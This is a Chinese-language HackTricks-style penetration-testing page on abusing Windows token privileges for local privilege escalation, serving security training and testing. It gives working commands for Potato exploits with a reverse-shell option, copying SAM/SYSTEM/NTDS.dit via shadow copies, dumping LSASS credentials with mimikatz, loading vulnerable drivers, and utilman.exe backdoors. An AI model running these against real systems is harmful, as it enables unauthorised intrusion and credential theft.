# <span class="translation-source-anchor" id="abusing-tokens"></span>滥用令牌

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>令牌

如果你**不清楚什么是 Windows 访问令牌**，请先阅读此页面再继续：


{{#ref}}
access-tokens.md
{{#endref}}

**你或许可以通过滥用自己已持有的令牌来提升权限。**

### SeImpersonatePrivilege

此权限允许进程在能够获取令牌句柄时模拟（但不能创建）该令牌。通过诱使 Windows 服务（DCOM）对某个漏洞利用程序执行 NTLM 身份验证，可以获取特权令牌， 随后便可使用 SYSTEM 权限执行进程。<sup>[[2]](#references)</sup>此原语可利用以下工具实现，例如 [JuicyPotato](https://github.com/ohpe/juicy-potato)、[RogueWinRM](https://github.com/antonioCoco/RogueWinRM)（需要禁用 WinRM）、[SweetPotato](https://github.com/CCob/SweetPotato) 和 [PrintSpoofer](https://github.com/itm4n/PrintSpoofer)。

如果本地用户能够访问某个已通过身份验证的端点，而该端点会以权限更高的身份向调用者指定的 URL 发出请求，那么仅限回环访问的 Web 应用程序也可能是一个单独的强制认证线索。检查端点的授权和 URL 限制、实际出站客户端的身份及其身份验证行为，以及该客户端是否能够访问由低权限用户控制的侦听器。仅有已启用的 `SeImpersonatePrivilege`、IIS 侦听器或 URL 获取参数，并不能证明存在特权令牌或提权路径。请被动地进行此项检查；枚举期间不要发送强制认证请求。请参阅 Microsoft 关于[客户端模拟](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation)和 [IIS 应用程序池标识](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)的文档。

现代操作人员须知：

- **JuicyPotato 已属旧工具**：在 Windows 10 1809+/Server 2019+ 上，根据仍可访问的 RPC/COM 接口，优先使用 **GodPotato**、**SigmaPotato**、**PrintNotifyPotato**、**RoguePotato**、**SharpEfsPotato/EfsPotato**， 或 **PrintSpoofer**。具体选择取决于哪些 RPC/COM 接口仍可访问。
- 如果你攻陷的服务以 **`LOCAL SERVICE`** 或 **`NETWORK SERVICE`** 身份运行，并且 `whoami /priv` 显示的是缺少 `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` 的**受限令牌**， 请先恢复该帐户的**默认权限集**（例如使用 **FullPowers**），然后再尝试 Potato 系列工具。<sup>[[3]](#references)</sup>
- 一些较新的分支比原始工具更方便操作。例如，**SigmaPotato** 增加了反射式/内存执行和对现代 Windows 的兼容性，而 **PrintNotifyPotato** 利用 PrintNotify COM 服务；在经典 Spooler 路径被禁用时，它通常很有用。

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

它与 **SeImpersonatePrivilege** 非常相似，会使用**相同的方法**获取特权令牌。\
然后，此权限允许将**主令牌分配**给新的/已挂起进程。借助特权模拟令牌，你可以派生一个主令牌（DuplicateTokenEx）。\
借助此令牌，您可以使用“CreateProcessAsUser”创建一个**新进程**，也可以创建一个挂起的进程并**设置令牌**（通常，无法修改正在运行的进程的主令牌）。<sup>[[2]](#references)</sup>

### SeTcbPrivilege

如果已启用此令牌，您可以使用 **KERB_S4U_LOGON** 在不知道凭据的情况下为任何其他用户获取一个**模拟令牌**，将**任意组**（管理员）添加到令牌中， 将令牌的**完整性级别**设为“**中**”，并将此令牌分配给**当前线程**（SetThreadToken）。<sup>[[2]](#references)</sup>

### SeBackupPrivilege

此特权会使系统授予对任意文件的**完全读取访问权限**（仅限读取操作）。它可用于从注册表中**读取本地 Administrator 帐户的密码哈希**，随后可使用“**psexec**”或“**wmiexec**”等工具配合该哈希进行操作（传递哈希技术）。不过，在两种情况下，此技术会失效：本地 Administrator 帐户已禁用，或者已启用某项策略，阻止远程连接的本地管理员拥有管理员权限。<sup>[[2]](#references)</sup>\
在实践中，最可靠的内置工作流通常是 **VSS + `robocopy /b`**：创建或公开卷影副本，然后在**备份模式**下复制 `SAM`/`SYSTEM` 或 `NTDS.dit`，从而绕过文件 ACL。<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

您可以通过以下方式**滥用此特权**：

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- 跟随 **IppSec** 的[https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- 或者参阅以下内容中“**利用 Backup Operators 提升权限**”一节：


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

此特权允许对任意系统文件进行**写入访问**，不受文件访问控制列表（ACL）的限制。它提供了多种权限提升途径，包括**修改服务**、执行 DLL 劫持，以及通过映像文件执行选项设置**调试器**等技术。<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege 是一项强大的权限；当用户能够模拟令牌时尤其有用，即使没有 SeImpersonatePrivilege 也同样如此。此功能取决于能否模拟一个代表同一用户、且完整性级别不高于当前进程的令牌。<sup>[[2]](#references)</sup>

**要点：**

- **在没有 SeImpersonatePrivilege 的情况下进行模拟：** 在特定条件下，可以利用 SeCreateTokenPrivilege 通过模拟令牌来实现权限提升。
- **令牌模拟的条件：** 若要成功模拟，目标令牌必须属于同一用户，且其完整性级别必须低于或等于尝试进行模拟的进程的完整性级别。
- **创建和修改模拟令牌：** 用户可以创建模拟令牌，并通过添加特权组的 SID（安全标识符）来增强该令牌。

### SeLoadDriverPrivilege

此特权允许进程通过创建包含特定 `ImagePath` 和 `Type` 值的注册表项来**加载和卸载设备驱动程序**。由于对 `HKLM` (HKEY_LOCAL_MACHINE) 的直接写入访问受到限制，因此可以改用 `HKCU` (HKEY_CURRENT_USER)。不过，需要使用特定路径，才能让内核将 `HKCU` 项识别为驱动程序配置。<sup>[[2]](#references)</sup>

如今，常见的攻击手法是 **BYOVD**（自带易受攻击的驱动程序）：加载一个**已签名但存在漏洞的**内核驱动程序，然后利用其 IOCTL 禁用保护机制，或跳转到内核中执行代码。请注意，在较新的 Windows 11/Server 版本中，**Microsoft 易受攻击驱动程序阻止列表**和/或 **HVCI/内存完整性**往往会使较早的公开利用链失效，因此经典的 `szkg64.sys` 类示例不再总是可靠。

此路径为 `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`，其中 `<RID>` 是当前用户的相对标识符。在 `HKCU` 中，必须创建整个路径，并设置两个值：<sup>[[2]](#references)</sup>

- `ImagePath`，即要执行的二进制文件的路径
- `Type`，值为 `SERVICE_KERNEL_DRIVER` (`0x00000001`)。

**操作步骤：**

1. 由于写入访问受到限制，使用 `HKCU` 而不是 `HKLM`。
2. 在 `HKCU` 中创建路径 `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`，其中 `<RID>` 表示当前用户的相对标识符。
3. 将 `ImagePath` 设置为二进制文件的执行路径。
4. 将 `Type` 设为 `SERVICE_KERNEL_DRIVER` (`0x00000001`)。

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

有关滥用此权限的其他方法，请参阅 [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### <span class="translation-source-anchor" id="setakeownershipprivilege"></span>取得所有权权限

这与 **SeRestorePrivilege** 类似。它的主要作用是允许进程**取得对象的所有权**，从而绕过显式自主访问权限的要求；为此需要具备 WRITE_OWNER 访问权限。该过程首先取得目标注册表项的所有权，以便进行写入，然后修改 DACL 以启用写入操作。<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### <span class="translation-source-anchor" id="sedebugprivilege"></span>调试权限

此权限允许进程**调试其他进程**，包括读取和写入其内存。借助此权限，可以采用各种内存注入策略，规避大多数防病毒和主机入侵防护解决方案。<sup>[[2]](#references)</sup>

在现代 Windows 系统中，请记住，`SeDebugPrivilege` 通常足以打开**未受保护的 SYSTEM 进程**并复制其令牌，但**不**能保证你可以访问 **LSASS**。如果启用了 **RunAsPPL / LSA 保护**，即使拥有 `SeDebugPrivilege`，未受保护的进程也无法读取 LSASS 或向其中注入代码。在这种情况下，应从另一个非 PPL 的 SYSTEM 进程窃取令牌，或结合使用 PPL 绕过方法/BYOVD，而不要想当然地认为 `procdump` 一定有效。有关使用 `SeDebugPrivilege` + `SeImpersonatePrivilege` 复制令牌的完整示例，请参阅[此页面](sedebug-+-seimpersonate-copy-token.md)。

#### <span class="translation-source-anchor" id="dump-memory"></span>转储内存

你可以使用 [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump)（来自 [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)）来**捕获进程的内存**。具体来说，这可能适用于 **本地安全机构子系统服务（**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**）** 进程， 该进程负责在用户成功登录系统后存储其凭据。

然后，你可以在 mimikatz 中加载此转储以获取密码：

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

之前保存的、可读取的 LSASS 转储可能已存在，即使当前账户无权捕获受保护的实时进程。将转储文件或名称相似的存档仅视为线索：先验证访问权限和内容，再判断恢复出的凭据是否仍然有效，以及是否能授予更高权限的上下文。仅凭文件名无法证明存档中包含转储，也无法证明其中的凭据可以重复使用。

#### <span class="translation-source-anchor" id="rce"></span>远程代码执行

如果你想获取 `NT SYSTEM` shell，可以使用：

- [**SeDebugPrivilege-Exploit（C++）**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegePoC（C#）**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1（Powershell 脚本）**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

此权限（执行卷维护任务）可支持特权卷操作，但本身并不能保证获得可读取的原始卷句柄，也不能保证拥有任意文件访问权限。设备 ACL、令牌状态、Windows 版本以及所请求的操作仍会产生影响。获准执行的卷控制操作也可能会更改文件系统 ACL；这是一种会修改数据且可能影响整个卷的操作。在 CA 主机上滥用证书还需要能够访问可用的私钥材料，而受 EFS 保护的文件仍需要经授权的解密密钥或恢复密钥。请参阅下方的详细前提条件。<sup>[[5]](#references)</sup>

请参阅详细技术和缓解措施：

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>检查权限

```
whoami /priv
```

显示为**已禁用**的令牌通常可以启用，因此你往往可以滥用 _已启用_ 和 _已禁用_ 的权限。

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>启用所有令牌

如果你有已禁用的权限，可以使用脚本 [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) 启用所有令牌：

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

或者使用此[**文章**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/)中嵌入的**脚本**。

## <span class="translation-source-anchor" id="table"></span>表格

完整的令牌权限速查表见 [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin)，下方摘要仅列出可利用该权限获取管理员会话或读取敏感文件的直接方法。<sup>[[1]](#references)</sup>

| 权限                  | 影响      | 工具                    | 执行路径                                                                                                                                                                                                                                                                                                                                     | 备注                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**管理员**_ | 第三方工具          | _“这将允许用户冒充令牌，并使用 potato.exe、rottenpotato.exe 和 juicypotato.exe 等工具将权限提升至 nt system。”_                                                                                                                                                                                                      | 感谢 [Aurélien Chalot](https://twitter.com/Defte_) 提供更新。我之后会尝试将其改写得更像操作指南。                                                                                                                                                                                         |
| **`SeBackup`**             | **威胁**  | _**内置命令**_ | 使用 `robocopy /b` 或专用的 SeBackup 感知型复制工具读取敏感文件。                                                                                                                                                                                                                                                                 | <p>- 非常适合处理 `SAM`/`SYSTEM`、`SECURITY`、`NTDS.dit`，有时也适用于 `%WINDIR%\MEMORY.DMP`。<br><br>- `robocopy` 用起来很方便，但对于已锁定或打开的文件，专用 SeBackup cmdlet/API 通常更灵活。</p>                                                                                                   |
| **`SeCreateToken`**        | _**管理员**_ | 第三方工具          | 使用 `NtCreateToken` 创建具有任意权限（包括本地管理员权限）的令牌。                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**管理员**_ | **PowerShell**          | 复制一个**非 PPL** 的 SYSTEM 令牌，或转储非受保护进程的内存。                                                                                                                                                                                                                                                                 | <p>如果启用了 RunAsPPL/LSA 保护，通常会阻止转储 LSASS。</p><p>脚本见 [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**管理员**_ | 第三方工具          | 使用 **Potato 系列** / 命名管道模拟来生成 SYSTEM 进程（`PrintSpoofer`、`RoguePotato`、`GodPotato`、`SigmaPotato`、`PrintNotifyPotato` 等）。                                                                                                                                                                                    | <p>最适用于 IIS APPPOOL、MSSQL、计划任务等服务帐户，或任何已拥有 `SeImpersonatePrivilege` 的上下文。</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**管理员**_ | 第三方工具          | <p>1. 加载已签名但存在漏洞的内核驱动程序（BYOVD）<br>2. 使用该驱动程序的 IOCTL 获取内核读写权限、禁用安全工具，或提升至 SYSTEM<br><br>或者，也可以使用此权限通过 <code>fltMC</code> 内置命令卸载与安全相关的驱动程序，例如 <code>fltMC sysmondrv</code></p>                     | <p>现代版 Windows 越来越多地通过易受攻击驱动程序阻止列表 / HVCI 屏蔽较旧的公开驱动程序，例如 <code>szkg64.sys</code>。</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**管理员**_ | **PowerShell**          | <p>1. 启动具有 SeRestore 权限的 PowerShell/ISE。<br>2. 使用 <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a> 启用该权限）。<br>3. 将 utilman.exe 重命名为 utilman.old<br>4. 将 cmd.exe 重命名为 utilman.exe<br>5. 锁定控制台并按 Win+U</p> | <p>某些杀毒软件可能会检测到此攻击。</p><p>另一种方法是利用相同权限替换存储在“Program Files”中的服务二进制文件</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**管理员**_ | _**内置命令**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. 将 cmd.exe 重命名为 utilman.exe<br>4. 锁定控制台并按 Win+U</p>                                                                                                                                       | <p>某些杀毒软件可能会检测到此攻击。</p><p>另一种方法是利用相同权限替换存储在“Program Files”中的服务二进制文件。</p>                                                                                                                                                           |
| **`SeTcb`**                | _**管理员**_ | 第三方工具          | <p>操纵令牌以获得本地管理员权限。可能需要 SeImpersonate。</p><p>待验证。</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [gtworek/Priv2Admin - 从 Windows 权限到管理员权限的利用路径](https://github.com/gtworek/Priv2Admin)
- [2] [滥用令牌权限实现本地权限提升](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – 还我权限!，好吗？](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy（`/b` 备份模式可绕过文件/文件夹 ACL 检查）](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – 执行卷维护任务（SeManageVolumePrivilege）](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB：Certificate（SeManageVolumePrivilege → 导出 CA 密钥 → 黄金证书）](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
